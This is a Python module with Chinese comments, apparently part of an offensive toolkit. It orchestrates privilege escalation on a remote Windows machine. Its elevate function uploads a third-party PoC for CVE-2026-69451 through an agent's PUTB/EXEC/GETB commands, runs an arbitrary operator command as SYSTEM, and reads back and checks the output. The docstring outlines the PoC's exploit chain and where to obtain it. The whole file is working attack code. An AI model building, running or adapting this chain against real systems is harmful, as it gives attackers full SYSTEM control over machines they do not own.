# -*- coding: utf-8 -*-
"""借 CVE-2026-69451 的 PoC 把一条命令提到 SYSTEM（编排层：无 UI、无 print）。

链路只复用 Agent 行协议已有的三条命令，不新增协议：

    PUTB  上传 fastprox_eop.exe
    EXEC  运行 "<exe> --cmd \"<cmd>\" --out \"<out>\""
    GETB  读回输出文件

PoC 是第三方二进制（https://github.com/fj016/CVE-2026-69451-PoC ，用法
`fastprox_eop.exe --cmd "whoami /all" --out out.txt`），本仓库不内置；操作者把它放进
`tools/payloads/` 即可。本模块只回答三件事：命令怎么拼、输出怎么判、失败怎么说 ——
所以可以在没有 Windows 的机器上用假对象断言，不需要真的目标机。

为什么不用漏洞自己做：PoC 的链条（IWbemContext 类型混淆 + Winmgmt 堆地址泄露 +
假对象回收 + CFG 兼容调用）任何一步都得在真机上调试，重写一遍的风险远大于收益；
而工具的价值在「一条龙：上传 → 执行 → 读回 → 判定」，那才是本项目该做的部分。
"""
from __future__ import annotations

import os
import tempfile

from oseasy_toolkit.config import agent as AGENT


def _repo_root():
    """仓库根目录（本文件在 oseasy_toolkit/features/agent/ 下）。"""
    here = os.path.abspath(__file__)
    for _ in range(3):
        here = os.path.dirname(here)
    return here


def find_poc(extra=()):
    """找 PoC 二进制：环境变量 → tools/payloads/ → 当前目录 → extra。找不到返回空串。

    不主动下载：二进制从哪来、是否可信，交给操作者决定（工具只负责用）。
    """
    candidates = []
    env = os.environ.get("OSEASY_POC_FASTPROX")
    if env:
        candidates.append(env)
    root = _repo_root()
    candidates.append(os.path.join(root, AGENT.PAYLOAD_DIR, AGENT.FASTPROX_POC))
    candidates.append(os.path.join(os.getcwd(), AGENT.FASTPROX_POC))
    candidates.extend(extra)
    for one in candidates:
        if one and os.path.isfile(one):
            return one
    return ""


def _q(text):
    """按 Windows 命令行习惯加引号：内部的双引号用 \\" 转义。"""
    return '"%s"' % str(text).replace('"', '\\"')


def poc_command(exe, cmd, out):
    """拼 PoC 的命令行（参数顺序与官方用法一致：--cmd 先、--out 后）。"""
    return "%s --cmd %s --out %s" % (_q(exe), _q(cmd), _q(out))


def win_join(folder, name):
    """Windows 路径拼接（不能用 os.path.join：在 Linux 上会给反斜杠拼成正斜杠）。"""
    base = str(folder or "").rstrip("\\/")
    return base + "\\" + str(name) if base else str(name)


def looks_like_system(text):
    """输出里是否出现 SYSTEM 身份：`nt authority\\system` 或以 `\\system` 结尾的行。"""
    low = (text or "").lower()
    if "nt authority\\system" in low:
        return True
    for line in low.splitlines():
        if line.strip().endswith("\\system") or line.strip() == "system":
            return True
    return False


def elevate(agent, poc_local, cmd, on_log=None):
    """上传 PoC → 以 SYSTEM 执行 cmd → 读回输出（阻塞，调用方丢后台线程）。

    返回 dict：ok / output / exe / out。任何一步失败都抛异常，由调用方写日志。
    """
    say = on_log or (lambda text, tag="info": None)
    if not os.path.isfile(poc_local):
        raise RuntimeError("PoC 不存在：%s" % poc_local)
    # 目标机的 %TEMP%：EXEC 走 cmd.exe，%TEMP% 会被展开成当前用户（或 SYSTEM）的临时目录
    lines = [one for one in (agent.exec_cmd("echo %TEMP%") or "").splitlines() if one.strip()]
    temp_dir = lines[-1].strip() if lines else ""
    if not temp_dir or "%" in temp_dir:
        raise RuntimeError("取不到目标机的 %%TEMP%%：%r" % (temp_dir,))
    exe = win_join(temp_dir, AGENT.FASTPROX_POC)
    out = win_join(temp_dir, "oe_elev_out.txt")
    say("上传 %s（%s 字节）→ %s" % (os.path.basename(poc_local),
                                    os.path.getsize(poc_local), exe))
    agent.put_file(poc_local, exe)
    say("以 SYSTEM 执行：%s" % cmd)
    agent.exec_cmd(poc_command(exe, cmd, out))
    local = os.path.join(tempfile.mkdtemp(prefix="oe_elev_"), "out.txt")
    agent.download(out, local)
    with open(local, "rb") as fh:
        text = fh.read().decode("utf-8", "replace")
    return {"ok": looks_like_system(text), "output": text,
            "exe": exe, "out": out}


__all__ = ["find_poc", "poc_command", "win_join", "looks_like_system",
           "elevate"]
